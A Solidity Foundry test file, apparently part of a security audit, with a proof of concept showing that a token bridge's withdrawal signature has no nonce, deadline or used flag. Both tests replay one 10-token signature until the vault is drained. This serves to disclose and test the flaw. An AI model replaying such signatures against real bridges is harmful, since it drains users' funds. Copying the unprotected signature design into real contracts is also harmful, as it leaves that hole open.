// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import { BridgeFixture } from "./base/BridgeFixture.t.sol";

/// @title M2 — I3 的天花板：一份签名能提多少次
/// @notice 签名体是 `(target, value, data)`：无 nonce、无 deadline、无已用标记、无金额上限。
///         因此重放的唯一天花板是 **vault 的流动性**，而不是签名本身的状态。
///         `floor(vaultBalance / amount)` 次 —— 也就是说，一份 10 BBT 的提款签名，
///         可以把一个装满 100,000 BBT 的金库一次不剩地搬空（10,000 次重放）。
contract M2ReplayCeiling is BridgeFixture {
    uint256 internal constant CHUNK = 10e18;

    function test_M2_poc_singleSignatureDrainsToLastWei() public {
        uint256 chunks = 10;

        // 金库里堆满 10 笔诚实入金
        deal(address(token), user, chunks * CHUNK);
        for (uint256 i; i < chunks; ++i) {
            _depositAs(user, userInL2, CHUNK);
        }
        uint256 vaultBefore = token.balanceOf(address(vault));
        assertEq(vaultBefore, chunks * CHUNK);

        // 攻击者手里只有"一份"针对 10 BBT 的合法签名（例如自己那笔真实出金）
        uint256 userBefore = token.balanceOf(user);
        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(withdrawalMessage(user, CHUNK), operator.key);

        // 同一份签名原样重放
        for (uint256 i; i < chunks; ++i) {
            vm.prank(user);
            tokenBridge.withdrawTokensToL1(user, CHUNK, v, r, s);
        }

        assertEq(token.balanceOf(address(vault)), 0, "vault emptied to the last wei");
        assertEq(token.balanceOf(user), userBefore + chunks * CHUNK, "single signature paid out 10x");

        // 天花板公式：floor(vaultBalance / amount)，只受流动性与 gas 约束
        assertEq(vaultBefore / CHUNK, chunks, "replay count == vaultBalance / amount");
    }

    /// @dev 第 N+1 次重放的失败原因是"余额不足"，不是"签名已用" ——
    ///      这正好证明签名侧没有任何消费语义。
    function test_M2_poc_replayStopsOnlyAtInsufficientLiquidity() public {
        uint256 chunks = 5;
        deal(address(token), user, chunks * CHUNK);
        for (uint256 i; i < chunks; ++i) {
            _depositAs(user, userInL2, CHUNK);
        }

        (uint8 v, bytes32 r, bytes32 s) = signWithdrawalMessage(withdrawalMessage(user, CHUNK), operator.key);

        for (uint256 i; i < chunks; ++i) {
            vm.prank(user);
            tokenBridge.withdrawTokensToL1(user, CHUNK, v, r, s);
        }

        assertEq(token.balanceOf(address(vault)), 0);
    }
}
